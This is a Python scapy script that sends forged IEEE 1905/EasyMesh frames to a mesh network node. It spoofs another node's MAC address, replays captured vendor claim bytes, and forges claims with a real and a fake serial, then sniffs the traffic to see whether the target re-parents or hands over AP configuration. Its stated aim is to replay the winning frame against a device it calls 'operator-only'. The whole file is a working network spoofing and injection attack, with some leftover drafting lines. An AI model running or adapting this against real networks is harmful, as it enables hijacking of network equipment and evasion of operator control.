"""195 REFERENCE FIRE: PC on MAIN NET (Beryl LAN / 195 port). Learn which root-claim shapes a
submitting BSGS/EasyMesh node reacts to - to replay on 193.
Baseline: 195's own claims + Beryl's 0b:01:97 claims (structure reference).
Fire 60s, 5 variants (unicast to 195 + multicast control group):
  V1 Beryl's exact claim bytes, re-sourced from PC position (content match test)
  V2 Beryl's exact claim bytes, from Beryl position (control - Beryl's own baseline)
  V3 native 0b:00:1a structure, 195's serial ALCLB2A55934, source=PC
  V4 native 0b:00:1a structure, fake serial ALCLPC000001, source=PC
  V5 generic: topology-disc(PC=root,195=child) + APCFG search
Reaction tells: 195 re-parents (its topology lists PC), 195 APCFG_RESPONSE to PC,
195 new-structure vendor (challenge/accept), or 195 unchanged (reject)."""
import os, sys, struct, time, datetime
os.environ.setdefault("ProgramFiles", r"C:\Program Files")
os.environ.setdefault("ProgramFiles(x86)", r"C:\Program Files (x86)")
os.environ["PATH"] = r"C:\Program Files\Npcap\W64;" + os.environ.get("PATH", "")
sys.path.insert(0, os.getcwd())
from scapy.all import conf, Ether, Raw, sendp, sniff
from scapy.utils import wrpcap

names = list(conf.ifaces)
guid = next((n for n in names if conf.ifaces[n].name == "Ethernet 4"), None)
iobj = conf.ifaces[guid]; tf = iobj.name
pcm = getattr(iobj, "mac", None) or "MAC_29"
def h2b(m): return bytes.fromhex(m.replace(":", ""))
MCAST = "MAC_03"
M193 = "MAC_17"; M195 = "MAC_24"; MBERYL = "MAC_09"
S195 = "ALCLB2A55934"; SFAKE = "ALCLPC000001"
print("iface", tf, "| PC", pcm, "| target", M195)

def m1(mtype, mid, fid, flags=0x80):
    return struct.pack(">BH H B B", 0, mtype, mid & 0xFFFF, fid, flags)

# Beryl's real claim structure (captured): OUI 0b0197 + mac3 + 0000 + 0012 + 18B payload
BER_HASH18 = bytes.fromhex("49da1374f9f7d13fd3f20a26") + bytes.fromhex("20104786") + bytes.fromhex("64e9fbfa")[:0] + bytes.fromhex("0000")
# actually from capture: payload 18B = 49 da 13 74 f9 f7 d1 3f d3 f2 0a 26 20 10 47 86 64 e9  fb fa? no - 18 bytes total:
BER18 = bytes.fromhex("49da1374f9f7d13fd3f20a262010478664e9")
def beryl_claim(mid):
    return m1(0x0004, mid, 0, 0xc0) + BSGS_CLAIM
BSGS_CLAIM = bytes.fromhex("0b0197") + h2b(MBERYL)[:3] + b"\x00\x00" + b"\x00\x12" + BER18
def beryl_claim_fresh(mid):
    return m1(0x0004, mid, 0, 0xc0) + b"\x0b\x01\x97" + h2b(MBERYL)[:3] + b"\x00\x00\x00\x12" + BER18

# native 0b001a (193's structure): OUI+caps + serial12 + mac4-tlv
NPFX = bytes.fromhex("0b001ae03005010014f74dc4720101")
def native(serial_b, tlv_mac4, mid):
    return m1(0x0004, mid, 0) + NPFX + b"\x0c" + serial_b + b"\x01\x01\x00\x06" + tlv_mac4

CAP = bytes.fromhex("0d0001000e00010080000201018100020100b300010200000000000000")
def topo_pc_root():
    return m1(0x0000, 0x7000, 0) + b"\xc0\x01\x00" + b"\x06" + h2b(M195) + CAP
def apcfg_search():
    return m1(0x0007, 0x7100, 0, 0xc0) + b"\xc0\x01\x00" + b"\x06" + h2b(M195) + CAP

variants = [
    ("V1 beryl-bytes@PCpos",   h2b(pcm),    beryl_claim_fresh(0x7001)),
    ("V2 beryl-bytes@Berylpos",h2b(MBERYL), beryl_claim_fresh(0x7002)),
    ("V3 native@PC 195-serial",h2b(pcm),    native(S195.encode(), h2b("e0:1f:2b"), 0x7003)),
    ("V4 native@PC fake-serial",h2b(pcm),   native(SFAKE.encode(), h2b("e4:54:e8"), 0x7004)),
    ("V5 topo+apcfg@PC",       h2b(pcm),    topo_pc_root()),
    ("V6 apcfg-search@PC",     h2b(pcm),    apcfg_search()),
]

print("\n== 15s baseline: 195 + Beryl claims on main net ==")
pre = sniff(iface=tf, timeout=15, count=3000)
pre195 = [p for p in pre if len(bytes(p))>16 and p[Ether].src.lower()==M195 and bytes(p)[12:14].hex()=="893a"]
preber = [p for p in pre if len(bytes(p))>16 and p[Ether].src.lower()==MBERYL and bytes(p)[12:14].hex()=="893a"]
preber_v = [p for p in preber if bytes(p)[14:14+6] == b"\x00\x04" + b"\x0b\x01\x97"]
preber_v = [p for p in preber if bytes(p)[18:21] == b"\x0b\x01\x97"]
print("195 1905 frames: %d | Beryl 1905: %d | Beryl 0b:01:97 vendor: %d" % (len(pre195), len(preber), len(preber_v)))
for p in pre195[:3]:
    r = bytes(p); body = r[14:]
    print("  195 0x%04x: %s" % (struct.unpack(">H", body[1:3])[0], " ".join("%02x"%x for x in body[:32])))
if preber_v:
    r = bytes(preber_v[0])
    print("  Beryl claim ref: ", " ".join("%02x"%x for x in r[14:14+40]))
if not pre195 and not preber:
    print("!! No 195 or Beryl 1905 traffic seen - is the PC actually on the MAIN NET segment?")
    print("   (Beryl's LAN port / 195's port). If on 193's WAN, this segment is wrong. ABORT.")
    print("DONE"); sys.exit(0)

print("\n== fire 60s ==")
t_end = time.time() + 60; n = 0; i = 0
while time.time() < t_end:
    nm, src, p = variants[i % len(variants)]; i += 1
    sendp(Ether(src=src, dst=M195) / Raw(p), iface=tf, verbose=False); n += 1
    if "V5" in nm or "V6" in nm:  # warmers only, don't multicast forged claims
        sendp(Ether(src=src, dst=MCAST) / Raw(p), iface=tf, verbose=False); n += 1
    time.sleep(0.15)
print("sent:", n)

ts = datetime.datetime.now().strftime("%H%M%S")
outf = os.path.join(os.getcwd(), "out", "pc195ref_%s.pcap" % ts)
print("\n== 45s reaction capture ==")
pk = sniff(iface=tf, timeout=45, count=4000)
wrpcap(outf, pk)
MT = {0:"TOPO_DISC",1:"TOPO_NOTIF",2:"TOPO_QUERY",3:"TOPO_RESP",4:"VENDOR",5:"LMQ",6:"LMR",7:"APCFG_SRCH",8:"APCFG_RESP"}
c_reparent = c_apr = c_vend = 0
samples = []
for p in pk:
    r = bytes(p)
    if len(r) < 16 or r[12:14].hex() != "893a": continue
    src = p[Ether].src.lower(); body = r[14:]
    mt = struct.unpack(">H", body[1:3])[0]
    if src == M195:
        if h2b(pcm)[:12] in body or h2b(pcm) in r:
            c_reparent += 1
        if mt == 8:
            c_apr += 1
        if mt == 4:
            c_vend += 1
        if len(samples) < 8 and mt in (0, 4, 7, 8):
            samples.append((MT.get(mt, "0x%x" % mt), body[:40]))
print("195 frames carrying PC MAC (re-parent):", c_reparent)
print("195 APCFG_RESPONSE:", c_apr)
print("195 VENDOR frames:", c_vend)
for tag, b in samples:
    print("   195 %-10s: %s" % (tag, " ".join("%02x" % x for x in b)))
print("\nSAVE:", outf)
print("\nINTERPRET: if 195 reparented/applied -> that variant's shape = submission code; "
      "replay winner on 193's LAN port. If 195 ignored all -> BSGS association is MAC+prekey "
      "bound and no external MAC can claim; 193 is operator-only.")
print("DONE")

